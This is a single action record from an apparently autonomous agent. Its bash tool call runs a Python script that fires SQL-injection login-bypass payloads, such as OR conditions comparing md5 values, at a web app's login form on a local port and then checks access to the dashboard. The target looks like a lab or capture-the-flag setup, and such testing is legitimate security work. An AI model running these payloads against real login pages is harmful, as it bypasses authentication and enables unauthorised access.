# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c'EOF'\nimport hashlib, urllib.request, urllib.parse, http.cookiejar\n\ndef try_login(u,p):\n    cj=http.cookiejar.CookieJar()\n    op=urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))\n    data=urllib.parse.urlencode({'username':u,'password':p,'submit':'submit'}).encode()\n    b=op.open(urllib.request.Request('http://127.0.0.1:32827/index.php',data=data),timeout=10).read().decode()\n    try:\n        r=op.open('http://127.0.0.1:32827/dashboard.php',timeout=10)\n        dash=r.read().decode()\n        return b, (r.status, len(dash), 'Login' not in dash[:200])\n    except Exception as e:\n        return b, ('err',str(e)[:60])\n\ntests=[\n (\"xxx' OR md5('zzz')=md5('zzz')-- -\", 'zzz'),\n (\"xxx' OR '1'='1' AND password=md5('zzz')-- -\", 'zzz'),\n (\"admin' OR password=md5('zzz')-- -\", 'zzz'),\n (\"admin' AND password=md5('zzz')-- -\", 'zzz'),\n]\nfor u,p in tests:\n    b,d=try_login(u,p)\n    print(u[:50],'-\u003e',b,d)\nEOF","timeout":60},"identifier":"or_md5_login_check_session"}
```

